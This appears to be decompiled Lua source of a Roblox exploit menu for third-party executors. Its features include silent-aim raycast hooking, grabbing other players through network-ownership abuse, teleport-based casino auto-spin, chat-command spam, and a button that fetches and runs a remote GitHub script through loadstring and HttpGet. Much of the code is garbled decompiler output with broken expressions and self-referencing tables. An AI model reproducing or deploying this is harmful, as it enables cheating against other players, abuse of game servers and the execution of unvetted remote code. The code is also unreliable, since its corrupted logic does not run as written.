                    h = arg1_241;
                    
                    if h then
                        
                        g = h.FindFirstChild(h, "InPlot");
                    end;
                    
                    if h then
                        return h.InPlot.Value == true;
                    end;
                    
                    return false; 
                end;
                checkObjectInRaycast = function(...)
                    h = Workspace.CurrentCamera;
                    e = h.CFrame.Position;
                    
                    u = RaycastParams.new();
                    
                    u.FilterType = Enum.RaycastFilterType.Blacklist;
                    u.FilterDescendantsInstances = {
                        r26.Character
                    };
                    
                    d = Workspace;
                    v2 = d.Raycast(d, e, h.CFrame.LookVector * 30, u);
                    
                    if v2 then
                        v9 = v2.Instance;
                        
                        if v9.IsA(v9, "BasePart") and not isPlayerCharacter(v9) then
                            return true, (e - v2.Position).Magnitude;
                        end;
                    end;
                    
                    return false, math.huge; 
                end;
                CleanupGrab = function(...)
                    if _G.ActualFakeGrabParts then
                        d = DestroyGrabLine;
                        
                        d.FireServer(d, currentGrabbedPart);
                        
                        d = _G.ActualFakeGrabParts;
                        
                        d.Destroy(d);
                        
                        _G.ActualFakeGrabParts = nil;
                        
                        currentGrabbedPart = nil;
                    end;
                    
                    if r345 then
                        g = r345;
                        
                        g.Disconnect(g);
                    end;
                    
                    if r346 then
                        h = r346;
                        
                        h.Disconnect(h);
                    end;
                    
                    Workspace.CurrentCamera.CameraType = Enum.CameraType.Custom;
                    r35.MouseBehavior = Enum.MouseBehavior.Default;
                    
                    pcall(function(...)
                        u = r16;
                        d = r26.PlayerScripts.CharacterAndBeamMove.GrabNotifyEvent;
                        
                        d.Fire(d, false);
                        
                        return; 
                    end);
                    
                    return; 
                end;
                
                local function r348(arg1_242, ...)
                    r349 = arg1_242;
                    e = r26.Character;
                    u = r16;
                    v1 = "ActualFakeGrabParts";
                    d = _G[v1];
                    
                    if d then
                        if currentGrabbedPart == r349 then
                            return;
                        end;
                        
                        CleanupGrab();
                    end;
                    
                    if e then
                        d = _G[v1];
                        g = r349 and ("E0\xfbf9\xa0+j\xc3\xc4\x8a\xbe0\x13\xb7\xce6\xae\xb2").IsA("E0\xfbf9\xa0+j\xc3\xc4\x8a\xbe0\x13\xb7\xce6\xae\xb2", "BasePart");
                    end;
                    
                    if e then
                        if _G.RealGrabParts then
                            return;
                        end;
                        
                        d = r349.Parent;
                        
                        v1 = d.FindFirstChild(d, "Head");
                        d = r349.Parent;
                        u = d.FindFirstChildOfClass(d, "Humanoid");
                        g = v1;
                        
                        if v1 then
                            r350 = v1;
                            
                            if u then
                                g = u.Health < 1;
                            end;
                            
                            if u then
                                return;
                            end;
                            
                            d = SetNetworkOwner;
                            
                            d.FireServer(d, r350, Workspace.CurrentCamera.CFrame);
                            
                            d = CreateGrabLine;
                            
                            d.FireServer(d, r350);
                            
                            d = (r349.Position - Workspace.CurrentCamera.CFrame.Position).Magnitude;
                            pcDistance = d;
                            g = GrabPartsModel;
                            r351 = g.Clone(g);
                            g = r351;
                            
                            g.SetAttribute(g, "Fake", true);
                            
                            r351.Name = "GrabParts";
                            
                            g = r351.GrabPart;
                            v9 = "Color";
                            X = r26;
                            R = d;
                            P = X.FindFirstChild(X, "BeamColor");
                            j = P and r26.BeamColor.BallColorHolder.Value;
                            d = d;
                            
                            if P then
                                B[v4].GrabPart.Color = P and r26.BeamColor.BallColorHolder.Value;
                                
                                g = r351.BeamPart.GrabBeam;
                                R = d;
                                v9 = "Color";
                                X = r26;
                                
                                P = X.FindFirstChild(X, "BeamColor");
                                j = P and r26.BeamColor.ColorSequenceHolder.Color;
                                d = d;
                                
                                if P then
                                    B[v4].BeamPart.GrabBeam.Color = P and r26.BeamColor.ColorSequenceHolder.Color;
                                    r351.DragPart.Anchored = true;
                                    r351.GrabPart.WeldConstraint.Part1 = r349;
                                    r351.GrabPart.Position = r349.Position;
                                    r351.GrabPart.Anchored = false;
                                    r351.BeamPart.Anchored = true;
                                    
                                    R = d;
                                    
                                    X = e.FindFirstChild(e, "CamPart");
                                    P = 27254582407571;
                                    
                                    if X then
                                        X = e.CamPart;
                                        
                                        P = X.FindFirstChild(X, "Attachment");
                                    end;
                                    
                                    d = d;
                                    
                                    r351.BeamPart.GrabBeam.Attachment0 = P or nil;
                                    r351.Parent = Workspace;
                                    _G.ActualFakeGrabParts = r351;
                                    
                                    currentGrabbedPart = r349;
                                    
                                    task.spawn(function(...)
                                        task.wait(.2);
                                        
                                        if CheckNetworkOwnerShipOnPart(r350, true) == false then
                                            CleanupGrab();
                                        end;
                                        
                                        return; 
                                    end);
                                    
                                    v9 = r35.InputChanged;
                                    r345 = v9.Connect(v9, function(arg1_243, arg2_243, ...)
                                        h = arg1_243;
                                        
                                        if not arg2_243 and h.UserInputType == Enum.UserInputType.MouseWheel then
                                            R = 21816994359215;
                                            
                                            if h[r16[r15("-\xc7=\xb0\xdc$\xf7\x92", R)]].Z < 0 then
                                            else
                                                if h.Position.Z > 0 then
                                                    
                                                    pcDistance = math.clamp(pcDistance + 1, 3, 30);
                                                end;
                                            end;
                                        end;
                                        
                                        return; 
                                    end);
                                    v9 = r35.InputBegan;
                                    r346 = v9.Connect(v9, function(arg1_244, arg2_244, ...)
                                        if not arg2_244 and arg1_244.KeyCode == Enum.KeyCode.R then
                                        end;
                                        
                                        return; 
                                    end);
                                    
                                    task.spawn(function(...)
                                        pcall(function(...)
                                            h = r26.PlayerScripts;
                                            d = h.CharacterAndBeamMove.GrabNotifyEvent;
                                            
                                            d.Fire(d, true);
                                            
                                            return; 
                                        end);
                                        
                                        h = r351.Parent;
                                        g = h;
                                        
                                        while not h do
                                            if h then
                                                if _G.SilentAimV2 and not isPlayerCharacter(r349) then
                                                    break;
                                                else
                                                    H = 31852068731376;
                                                    
                                                    r351.DragPart.Position = Workspace[r16[r15(" \x8b\xc6`\xb8\xdf\xee\xf6\x03\x91\xda\xa4\xf9", H)]].CFrame.Position + Workspace.CurrentCamera.CFrame.LookVector * pcDistance;
                                                    
                                                    d = Workspace;
                                                    
                                                    if d.FindFirstChild(d, "RotateOrientPart") then
                                                        r351.DragPart.DragAttach.WorldOrientation = Workspace.RotateOrientPart.PartOrient.WorldOrientation;
                                                    end;
                                                    
                                                    r351.BeamPart.CFrame = CFrame.lookAt(r351.GrabPart.Position, r351.DragPart.Position, Vector3.new(0, 0, 1));
                                                    r351.BeamPart.GrabBeam.CurveSize1 = (r351.GrabPart.Position - r351.DragPart.Position).Magnitude * 1.5;
                                                    r351.GrabPart.BeamSound.PlaybackSpeed = (r351.GrabPart.Position - r351.DragPart.Position).Magnitude * 1.5 * 1.5 / 2 + 2.5;
                                                    
                                                    task.wait();
                                                end;
                                            end;
                                            
                                            CleanupGrab();
                                            
                                            return; 
                                        end;
                                        
                                        h = r349;
                                        
                                        g = h.IsDescendantOf(h, Workspace); 
                                    end);
                                    
                                    return;
                                else
                                    
                                    j = ColorSequence.new(Color3.new(1, 1, 1));
                                end;
                            else
                                
                                j = Color3.new(1, 1, 1);
                            end;
                        else
                            g = r349;
                        end;
                    end; 
                end;
                
                getNearestPlayer = function(...)
                    v2 = r222;
                    v1 = v2[2];
                    v2 = v2[1];
                    
                    for u, v4 in pairs(v2.GetPlayers(v2)) do
                        v9 = u;
                        
                        if v4 ~= r26 and (v4.Character and 46.FindFirstChild(46, "HumanoidRootPart")) then
                            if not isPlayerInPlot(v4) then
                                R = "Magnitude";
                                j = (r26.Character.HumanoidRootPart.Position - v4.Character.HumanoidRootPart.Position)[R];
                                
                                if j < maxDistance + 1 then
                                    R = j;
                                    h = v4;
                                    e = j;
                                end;
                            end;
                        end; 
                    end;
                    
                    return nil; 
                end;
                handleMouseButton1 = function(...)
                    if _G.ActualFakeGrabParts then
                        CleanupGrab();
                        
                        return;
                    end;
                    
                    e = checkObjectInRaycast();
                    
                    if _G.SilentAimV2 then
                        if e then
                            g = e[2] <= 30;
                        end;
                        
                        if e then
                            return;
                        end;
                        
                        v1 = getNearestPlayer();
                        
                        if v1 then
                            v9 = v1.Character;
                            
                            if v9 then
                                v9 = v1.Character;
                                
                                u = v9.FindFirstChild(v9, "HumanoidRootPart");
                            end;
                            
                            d = getNearestPlayer;
                            g = v9;
                        end;
                        
                        if v1 then
                            d = (r26.Character.HumanoidRootPart.Position - v1.Character.HumanoidRootPart.Position).Magnitude <= maxDistance;
                            
                            if d then
                                d = v1.Character;
                                
                                v2 = d.FindFirstChild(d, "Head");
                                
                                if v2 then
                                    r348(v2);
                                end;
                            end;
                        end;
                    end;
                    
                    return; 
                end;
                vm216 = MiscTab;
                
                vm216.CreateToggle(vm216, {
                    ["Name"] = "Silent Aim    <font face=\"GothamBlack\" color=\"rgb(47,245,89)\">[PC ONLY]</font>    <font face=\"GothamBlack\" color=\"rgb(123,67,89)\">BETA</font>",
                    ["CurrentValue"] = false,
                    ["Flag"] = "SilentAimToggle",
                    ["Callback"] = function(arg1_245, ...)
                        h = arg1_245;
                        
                        _G.SilentAimV2 = h;
                        
                        if h then
                            d = not r347;
                            
                            if d then
                                d = r35.InputBegan;
                                
                                r347 = d.Connect(d, function(arg1_246, ...)
                                    e = "UserInputType";
                                    
                                    if arg1_246[e] == Enum.UserInputType.MouseButton1 then
                                        handleMouseButton1();
                                    end;
                                    
                                    return; 
                                end);
                            end;
                        else
                            if r347 then
                                d = r347;
                                
                                d.Disconnect(d);
                            end;
                            
                            CleanupGrab();
                            
                            return;
                        end; 
                    end
                });
                
                vm216 = MiscTab;
                
                vm216.CreateParagraph(vm216, {
                    ["Title"] = "On which executor it work ?",
                    ["Content"] = "It work on  <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">EVERY PC executor</font> like <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">XENO</font>, <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">HYDROGEN</font>, <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">POTASSIUM</font> etc.."
                });
                
                Hitbox = {
                    "Head",
                    "Torso",
                    "Left Leg",
                    "Right Leg"
                };
                r83 = false;
                Distance = 30;
                vm210 = hookmetamethod;
                
                if vm210 then
                    vm219 = getrawmetatable;
                end;
                
                d = d;
                hookSupported = vm210;
                
                if not hookSupported then
                end;
                
                SilentAimFunction = function(arg1_247, arg2_247, ...)
                    h = arg1_247;
                    e = arg2_247;
                    
                    if not r83 or (not hookSupported or not r352) then
                        return r352(h, e);
                    end;
                    
                    u = math.huge;
                    d = pairs;
                    v4 = r222;
                    v9 = v4[3];
                    v4 = v4[1];
                    
                    for v9, R in v4, d(v4.GetPlayers(v4)) do
                        j = v9;
                        
                        if R ~= r26 and R.Character then
                            d = R.Character;
                            v12 = "\xc5\xe1\x1eV\xf7\xe7\x7f\xb1";
                            
                            P = d.FindFirstChildOfClass(d, r16[r15(v12, 24861173869880)]);
                            
                            if P then
                                H = P.Health > 0;
                            end;
                            
                            if P then
                                H = R.Character.HumanoidRootPart;
                                d = camera;
                                v12 = {
                                    d.WorldToScreenPoint(d, H.Position)
                                };
                                
                                X = d.WorldToScreenPoint(d, H.Position);
                                
                                if v12[2] then
                                    v12 = "Magnitude";
                                    v15 = (r26.Character.HumanoidRootPart.Position - H.Position)[v12];
                                    
                                    if v15 < u then
                                        v1 = R;
                                        v12 = v15;
                                        u = v15;
                                    end;
                                end;
                            end;
                        end; 
                    end;
                    
                    v9 = d;
                    
                    if nil then
                        d = pairs;
                        v2 = u <= Distance and nil.Character;
                    end;
                    
                    d = {
                        r352(h, e)
                    };
                    
                    if v1 then
                        R = r15;
                        
                        P = R("]\xa1}/\x1c\xfe`x\xd2", 8807325667333);
                        v9 = nil[r16[P]];
                        
                        v4 = v9.FindFirstChild(v9, Hitbox[math.random(1, #Hitbox)]);
                        
                        if v4 then
                            j = (v4.Position - camera.CFrame.Position).Unit * e;
                            R = {
                                ["Instance"] = v4,
                                ["Position"] = v4.Position,
                                ["Normal"] = Vector3.new(0, 1, 0),
                                ["Material"] = Enum.Material.Plastic
                            };
                            P = v4.CFrame;
                            
                            return R, P.ToObjectSpace(P, CFrame.new(R.Position));
                        end;
                    end;
                    
                    return r352(h, e); 
                end;
                vm213 = r26;
                
                PlayerScripts = vm213.WaitForChild(vm213, "PlayerScripts", 5);
                vm208 = PlayerScripts;
                vm213 = d;
                
                if vm208 then
                    vm208 = PlayerScripts;
                    
                    vm213 = vm208.FindFirstChild(vm208, "RaycastModule");
                end;
                
                d = d;
                vm209 = "hookSupported";
                raycastModule = vm213;
                vm221 = Env[vm209];
                vm204 = {};
                
                if vm221 then
                    vm204 = raycastModule;
                end;
                
                d = d;
                
                if vm204 then
                    
                    module = require(raycastModule);
                    vm209 = module;
                    
                    if vm209 then
                        vm204 = module.RaycastFromCam;
                    end;
                    
                    d = d;
                    
                    if vm209 then
                        r352 = module.RaycastFromCam;
                        
                        module.RaycastFromCam = function(arg1_248, arg2_248, ...)
                            return SilentAimFunction(arg1_248, arg2_248); 
                        end;
                    end;
                end;
                
                vm221 = MiscTab;
                
                vm221.CreateToggle(vm221, {
                    ["Name"] = "Silent Aim <font face=\"GothamBlack\" color=\"rgb(47,34,89)\">HOOK</font>",
                    ["CurrentValue"] = false,
                    ["Flag"] = "SilentAimToggle",
                    ["Callback"] = function(arg1_249, ...)
                        h = arg1_249;
                        r83 = h;
                        
                        if h then
                            g = not hookSupported;
                        end;
                        
                        d = h;
                        
                        if h then
                            g = r34;
                            
                            g.Notify(g, {
                                ["Title"] = "disabled",
                                ["Content"] = "Function disabled (hook not supported)",
                                ["Duration"] = 4,
                                ["Image"] = "x"
                            });
                            
                            r83 = false;
                        end;
                        
                        return; 
                    end
                });
                
                vm221 = MiscTab;
                
                vm221.CreateParagraph(vm221, {
                    ["Title"] = "On which executor it work ?",
                    ["Content"] = "It work on <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">good executor</font> like <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">DELTA</font>, <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">POTASSIUM</font> etc.."
                });
                
                vm221 = MiscTab;
                
                vm221.CreateLabel(vm221, "Script", "notebook-text");
                
                vm221 = MiscTab;
                
                vm221.CreateButton(vm221, {
                    ["Name"] = "Open  <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">Infinite Yield</font>",
                    ["Callback"] = function(...)
                        h = game;
                        
                        loadstring(h.HttpGet(h, "https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source"))();
                        
                        return; 
                    end
                });
                
                vm221 = MiscTab;
                
                vm221.CreateLabel(vm221, "Pleasant", "thumbs-up");
                
                r353 = 0.5;
                boomboxList = {};
                vm205 = MiscTab;
                
                vm205.CreateSlider(vm205, {
                    ["Name"] = "Boombox <font face=\"GothamBlack\" color=\"rgb(244,34,56)\">Volume</font>",
                    ["Range"] = {
                        0,
                        1
                    },
                    ["Increment"] = .1,
                    ["Suffix"] = "Volume",
                    ["CurrentValue"] = 0.5,
                    ["Flag"] = "BoomboxVolume",
                    ["Callback"] = function(arg1_250, ...)
                        h = arg1_250;
                        r353 = h;
                        
                        for u, v9 in pairs(boomboxList) do
                            v4 = arg1_250;
                            v2 = u;
                            j = v9.sound;
                            d = arg1_250;
                            
                            if j and v9.sound.Parent then
                                j = arg1_250;
                                
                                v9.sound.Volume = j;
                            end; 
                        end;
                        
                        return; 
                    end
                });
                task.spawn(function(...)
                    v1 = workspace;
                    h = v1[2];
                    v1 = v1[1];
                    
                    for e, v2 in pairs(v1.GetDescendants(v1)) do
                        u = e;
                        
                        if v2.Name == "Boombox" and v2.FindFirstChild(v2, "Speaker") then
                            v9 = v2.Speaker;
                            d = pairs;
                            H = v9.GetChildren;
                            j = H[2];
                            R = H[3];
                            
                            for R, H in d(H(v9)) do
                                v12 = B[e];
                                P = R;
                                t = r15;
                                v15 = "Sound";
                                
                                N = H.IsA(H, v15);
                                X = N;
                                
                                if N then
                                    v15 = Env[v4];
                                    v12 = H.Name;
                                    
                                    t = v12.find(v12, "01_Green");
                                    
                                    if t then
                                        X = t;
                                        d = v15;
                                        
                                        if X then
                                            table.insert(boomboxList, {
                                                ["sound"] = H
                                            });
                                            
                                            H.Volume = r353;
                                        end;
                                    end;
                                end; 
                            end;
                        end; 
                    end;
                    
                    return; 
                end);
                
                vm205 = workspace.DescendantAdded;
                
                vm205.Connect(vm205, function(arg1_251, ...)
                    h = arg1_251;
                    d = task.wait;
                    
                    d(.1);
                    
                    v9 = r15;
                    
                    if h.Name == "Boombox" and h.FindFirstChild(h, "Speaker") then
                        e = h.Speaker;
                        d = pairs;
                        v9 = e.GetChildren;
                        v2 = {
                            v9(e)
                        };
                        v1 = v9[2];
                        u = v9[3];
                        
                        for u, v4 in d(k("pairs")) do
                            v9 = u;
                            H = r16;
                            X = r15;
                            P = "Sound";
                            
                            R = v4.IsA(v4, P);
                            j = R;
                            
                            if R then
                                P = Env[g];
                                H = v4.Name;
                                
                                X = H.find(H, "01_Green");
                                
                                if X then
                                    j = X;
                                    d = P;
                                    
                                    if j then
                                        table.insert(boomboxList, {
                                            ["sound"] = v4
                                        });
                                        
                                        v4.Volume = r353;
                                    end;
                                end;
                            end; 
                        end;
                    end;
                    
                    return; 
                end);
                
                vm205 = MiscTab;
                
                vm205.CreateLabel(vm205, "Auto", "Repeat");
                
                GetPlayerCharacter = function(...)
                    h = r26.Character;
                    
                    if h then
                        h = r26.Character;
                        
                        g = h.FindFirstChild(h, "HumanoidRootPart");
                    end;
                    
                    if h then
                        return r26.Character;
                    end;
                    
                    return; 
                end;
                TeleportPlayer = function(arg1_252, ...)
                    
                    e = GetPlayerCharacter();
                    
                    if e then
                        v1 = arg1_252;
                        
                        e.HumanoidRootPart.CFrame = v1;
                    end;
                    
                    return; 
                end;
                lookAt = function(arg1_253, arg2_253, ...)
                    h = arg1_253;
                    v1 = (arg2_253 - h).Unit;
                    
                    u = v1.Cross(v1, Vector3.new(0, 1, 0));
                    
                    return CFrame.fromMatrix(h, u, u.Cross(u, v1)); 
                end;
                SNOWship = function(arg1_254, ...)
                    h = arg1_254;
                    
                    if h then
                        d = SetNetworkOwner;
                        
                        d.FireServer(d, h, lookAt(r26.Character.HumanoidRootPart.Position, h.Position));
                    end;
                    
                    return; 
                end;
                areAllSlotsNeon = function(...)
                    v1 = Workspace.Slots;
                    e = v1[3];
                    v1 = v1[1];
                    
                    for e, v2 in v1, pairs(v1.GetChildren(v1)) do
                        u = e;
                        
                        if v2.SlotHandle.LightBall.Material ~= Enum.Material.Neon then
                            return false;
                        else
                            
                        end; 
                    end;
                    
                    return true; 
                end;
                timeleft = Workspace.Slots.Slots.Screen.SlotGui.TimeLeftFrame.TimeText;
                vm223 = MiscTab;
                
                vm223.CreateToggle(vm223, {
                    ["Name"] = "Enable Auto\xe2\x80\x91Spin\t<font face=\"GothamBlack\" color=\"rgb(0,26,255)\">CASINO</font>",
                    ["CurrentValue"] = false,
                    ["Flag"] = "spin_toggle",
                    ["Callback"] = function(arg1_255, ...)
                        h = arg1_255;
                        
                        _G.AutoSpin = h;
                        
                        if h then
                            while _G.AutoSpin do
                                if areAllSlotsNeon() then
                                    j = r16;
                                    v2 = Workspace.Slots;
                                    v2 = "pairs";
                                    
                                    for u, v4 in pairs(v2.GetChildren(v2)) do
                                        v9 = u;
                                        j = v4.SlotHandle.Handle;
                                        
                                        j.CanCollide = false;
                                        
                                        for P = 1, 10 do
                                            R = P;
                                            
                                            TeleportPlayer(j.CFrame + Vector3.new(0, 5, 0));
                                            
                                            SNOWship(j);
                                            
                                            task.wait(.15); 
                                        end;
                                        
                                        j.CanCollide = true;
                                        
                                        task.wait(.4);
                                        
                                        if not areAllSlotsNeon() then
                                            
                                        else
                                            
                                        end; 
                                    end;
                                    
                                    TeleportPlayer(r26.Character.HumanoidRootPart.CFrame);
                                    
                                    task.wait(3);
                                end; 
                            end;
                        end;
                        
                        return; 
                    end
                });
                
                vm223 = MiscTab;
                TimeDisplay = vm223.CreateLabel(vm223, "Time Remaining: 0:00");
                vm223 = timeleft.Changed;
                
                vm223.Connect(vm223, function(arg1_256, ...)
                    d = arg1_256 == "Text";
                    
                    if d then
                        d = TimeDisplay;
                        
                        d.Set(d, "Time Remaining: " .. timeleft.Text);
                    end;
                    
                    return; 
                end);
                
                vm223 = FunTab;
                
                vm223.CreateLabel(vm223, "Chat", "message-circle-more");
                
                spamEnabled = false;
                currentKeyword = "kick";
                vm225 = r25.Heartbeat;
                
                vm225.Connect(vm225, function(...)
                    if spamEnabled and currentKeyword ~= nil then
                        pcall(function(...)
                            local o = {
                                o[1],
                                o[2],
                                o[3]
                            };
                            
                            d = B[o[1]];
                            h = "/clear " .. tostring(currentKeyword);
                            
                            d.SendAsync(d, h);
                            
                            return; 
                        end);
                    end;
                    
                    return; 
                end);
                
                vm225 = FunTab;
                
                vm225.CreateToggle(vm225, {
                    ["Name"] = "Enable Spam    <font face=\"GothamBlack\" color=\"rgb(0,26,255)\">LOUD</font>",
                    ["CurrentValue"] = false,
                    ["Flag"] = "SpamToggle",
                    ["Callback"] = function(arg1_257, ...)
                        spamEnabled = arg1_257;
                        
                        return; 
                    end
                });
                
                vm225 = FunTab;
                
                vm225.CreateDropdown(vm225, {
                    ["Name"] = "Select Keyword",
                    ["Options"] = keywords,
                    ["CurrentOption"] = "kick",
                    ["Flag"] = "KeywordDropdown",
                    ["Callback"] = function(arg1_258, ...)
                        h = arg1_258;
                        g = "table";
                        
                        if typeof(h) == g then
                            currentKeyword = h[1];
                        else
                            g = arg1_258;
                            currentKeyword = g;
                        end;
                        
                        return; 
                    end
                });
                
                vm225 = FunTab;
                
                vm225.CreateLabel(vm225, "Animation", "party-popper");
                
                player = r222.LocalPlayer;
                humanoid = nil;
                animator = nil;
                animationTrack = nil;
                animations = {
                    ["Crouch"] = "rbxassetid://6980229055",
                    ["FireFlail"] = "rbxassetid://11227676639",
                    ["Flail"] = "rbxassetid://7047322890",
                    ["Typing"] = "rbxassetid://7004578012"
                };
                currentAnimation = "Crouch";
                animEnabled = false;
                setupCharacter = function(arg1_259, ...)
                    h = arg1_259;
                    
                    humanoid = h.WaitForChild(h, "Humanoid");
                    g = humanoid;
                    animator = g.FindFirstChildOfClass(g, "Animator");
                    
                    if not animator then
                        
                        animator = Instance.new("Animator");
                        
                        animator.Parent = humanoid;
                    end;
                    
                    return; 
                end;
                
                if player.Character then
                    setupCharacter(player.Character);
                end;
                
                vm246 = player.CharacterAdded;
                
                vm246.Connect(vm246, setupCharacter);
                
                vm246 = r25.Heartbeat;
                
                vm246.Connect(vm246, function(...)
                    if animEnabled and (humanoid and animator) then
                        if not animationTrack or not animationTrack.IsPlaying then
                            
                            h = Instance.new("Animation");
                            
                            h.AnimationId = animations[currentAnimation];
                            
                            d = animator;
                            animationTrack = d.LoadAnimation(d, h);
                            d = animationTrack;
                            
                            d.Play(d);
                        end;
                    else
                        if animationTrack then
                            d = animationTrack;
                            
                            d.Stop(d);
                            
                            animationTrack = nil;
                        end;
                        
                        return;
                    end; 
                end);
                
                vm246 = FunTab;
                
                vm246.CreateToggle(vm246, {
                    ["Name"] = "Play Animation\t <font face=\"GothamBlack\" color=\"rgb(0,255,0)\">ANIM</font>",
                    ["CurrentValue"] = false,
                    ["Flag"] = "AnimToggle",
                    ["Callback"] = function(arg1_260, ...)
                        animEnabled = arg1_260;
                        
                        return; 
                    end
                });
                
                vm246 = FunTab;
                
                vm246.CreateDropdown(vm246, {
                    ["Name"] = "Select Animation",
                    ["Options"] = {
                        "Crouch",
                        "FireFlail",
                        "Flail",
                        "Typing"
                    },
                    ["CurrentOption"] = "Crouch",
                    ["Flag"] = "AnimDropdown",
                    ["Callback"] = function(arg1_261, ...)
                        h = arg1_261;
                        g = "table";
                        
                        if typeof(h) == g then
                            currentAnimation = h[1];
                        else
                            g = arg1_261;
                            currentAnimation = g;
                        end;
                        
                        if animationTrack then
                            e = animationTrack;
                            
                            e.Stop(e);
                            
                            animationTrack = nil;
                        end;
                        
                        return; 
                    end
                });
                
                vm246 = FunTab;
                
                vm246.CreateLabel(vm246, "Wings", "bird");
                
                r354 = false;
                WingsSpeed = 2.5;
                WingsAngle = 35;
                AutoRegrab = false;
                r355 = "PalletLightBrown";
                r356 = "WingPallet";
                PalletAmount = 12;
                WingDistance = 23;
                r357 = {};
                r358 = {};
                spawnCooldown = false;
                r359 = 0;
                r360 = 0;
                r361 = {};
                offsets = {
                    CFrame.new(-WingDistance / 2, 0, 1),
                    CFrame.new(WingDistance / 2, 0, 1)
                };
                getCurrentSpawnFolder = function(...)
                    e = r16;
                    h = "Value";
                    
                    if r39[h] then
                        
                        h = GetOwnedPlot();
                        
                        if not h then
                            return nil;
                        end;
                        
                        d = workspace;
                        
                        e = d.FindFirstChild(d, "PlotItems");
                        
                        if e then
                            return e.FindFirstChild(e, "Plot" .. h);
                        end;
                        
                        return nil;
                    end;
                    
                    d = workspace;
                    
                    h = d.FindFirstChild(d, r26.Name .. "SpawnedInToys");
                    d = not h;
                    
                    if d then
                        d = workspace;
                        
                        h = d.WaitForChild(d, r26.Name .. "SpawnedInToys", 15);
                    end;
                    
                    return h; 
                end;
                watchFolder = function(arg1_262, ...)
                    h = arg1_262;
                    
                    if not h or r361[h] then
                        return;
                    end;
                    
                    v2 = h.GetChildren;
                    
                    r361[h] = true;
                    
                    u = {
                        v2(h)
                    };
                    e = v2[2];
                    u = v2[1];
                    
                    for v1, v9 in ipairs(k(u)) do
                        v2 = v1;
                        
                        if v9 then
                            v4 = v9.Name == r355;
                        end;
                        
                        if v9 then
                            task.wait(.2);
                            
                            v9.Name = r356;
                            
                            forceNetworkOwnership(v9);
                            
                            setupAntiGrab(v9);
                        end; 
                    end;
                    
                    d = h.ChildAdded;
                    
                    d.Connect(d, function(arg1_263, ...)
                        h = arg1_263;
                        
                        if not r354 then
                            return;
                        end;
                        
                        if h then
                            v1 = h.Name;
                            g = v1 == r355;
                        end;
                        
                        if h then
                            v1 = r16;
                            
                            task.wait(.2);
                            
                            h.Name = r356;
                            
                            forceNetworkOwnership(h);
                            
                            setupAntiGrab(h);
                        end;
                        
                        return; 
                    end);
                    
                    return; 
                end;
                vm232 = FunTab;
                
                vm232.CreateToggle(vm232, {
                    ["Name"] = "Enable Wings    <font face=\"GothamBlack\" color=\"rgb(15,255,130)\">FLY</font>   <font face=\"GothamBlack\" color=\"rgb(255,255,255)\">WING</font>",
                    ["CurrentValue"] = r354,
                    ["Callback"] = function(arg1_264, ...)
                        r362 = arg1_264;
                        
                        pcall(function(...)
                            local o = {
                                o[1],
                                216,
                                o[2],
                                o[3],
                                o[4],
                                o[5],
                                o[6],
                                o[7]
                            };
                            
                            if B[o[1]] == r362 then
                                return;
                            end;
                            
                            B[o[1]] = r362;
                            
                            if not B[o[1]] then
                                e = "getAllPalletFolders";
                                spawnCooldown = false;
                                v2 = v9[3];
                                
                                for v2, v9 in v9[1], ipairs(Env[e]()) do
                                    h = v2;
                                    
                                    for j = #v9.GetChildren(v9), 1, -1 do
                                        r363 = v9.GetChildren(v9)[j];
                                        d = r362;
                                        
                                        if r363 and r363.Name == B[o[3]] then
                                            pcall(function(...)
                                                d = DeleteToyRE;
                                                
                                                d.FireServer(d, r363);
                                                
                                                return; 
                                            end);
                                            
                                            B[o[4]][r363] = nil;
                                        end; 
                                    end; 
                                end;
                                
                                v9 = B[o[5]];
                                v2 = v4[3];
                                
                                for v2, v9 in v4[1], ipairs(v9) do
                                    h = v2;
                                    v4 = v9;
                                    
                                    if v9 then
                                        v4 = v9.Handle;
                                    end;
                                    
                                    if v4 then
                                        v4 = v9.Handle;
                                        
                                        v4.Destroy(v4);
                                    end;
                                    
                                    if v9 then
                                        v4 = v9.Segments;
                                    end;
                                    
                                    d = r362;
                                    
                                    if v9 then
                                        
                                        j = ipairs(v9.Segments);
                                        P = X[3];
                                        R = X[2];
                                    end; 
                                end;
                                
                                B[o[5]] = {};
                                B[o[6]] = {};
                                
                                return;
                            end;
                            
                            e = rebuildWings;
                            
                            e();
                            
                            v4 = j[3];
                            
                            for v4, j in j[1], ipairs(getAllPalletFolders()) do
                                e = v4;
                                
                                watchFolder(j); 
                            end;
                            
                            return; 
                        end);
                        
                        return; 
                    end
                });
                
                vm232 = FunTab;
                
                vm232.CreateSlider(vm232, {
                    ["Name"] = "Pallet Amount    <font face=\"GothamBlack\" color=\"rgb(255,255,0)\">SIZE</font>",
                    ["Range"] = {
                        2,
                        20
                    },
                    ["Increment"] = 2,
                    ["CurrentValue"] = PalletAmount,
                    ["Callback"] = function(arg1_265, ...)
                        r364 = arg1_265;
                        
                        pcall(function(...)
                            d = r364;
                            PalletAmount = d;
                            e = r364;
                            
                            if e < PalletAmount then
                                cleanupExcess();
                            end;
                            
                            rebuildWings();
                            
                            d = d;
                            
                            if B[o[1]] and B[o[2]].Character then
                                g = B[o[2]].Character;
                                
                                r365 = g.FindFirstChild(g, "HumanoidRootPart");
                                
                                if r365 then
                                    u = PalletAmount - countAllWingPallets();
                                    
                                    if u > 0 then
                                        v9 = PalletAmount - e;
                                        spawnCooldown = true;
                                        
                                        for s = 1, v9 do
                                            r366 = v4;
                                            
                                            task.spawn(function(...)
                                                local o = {
                                                    o[3],
                                                    o[4],
                                                    73,
                                                    159
                                                };
                                                
                                                task.wait((r366 - 1) * .1);
                                                
                                                spawnPalletsSingle(r365);
                                                
                                                return; 
                                            end); 
                                        end;
                                        
                                        task.delay(2, function(...)
                                            spawnCooldown = false;
                                            
                                            return; 
                                        end);
                                    end;
                                end;
                            end;
                            
                            return; 
                        end);
                        
                        return; 
                    end
                });
                
                vm232 = FunTab;
                
                vm232.CreateToggle(vm232, {
                    ["Name"] = "Auto Regrab   <font face=\"GothamBlack\" color=\"rgb(255, 150, 51)\">ANTIS</font>",
                    ["CurrentValue"] = false,
                    ["Callback"] = function(arg1_266, ...)
                        AutoRegrab = arg1_266;
                        
                        return; 
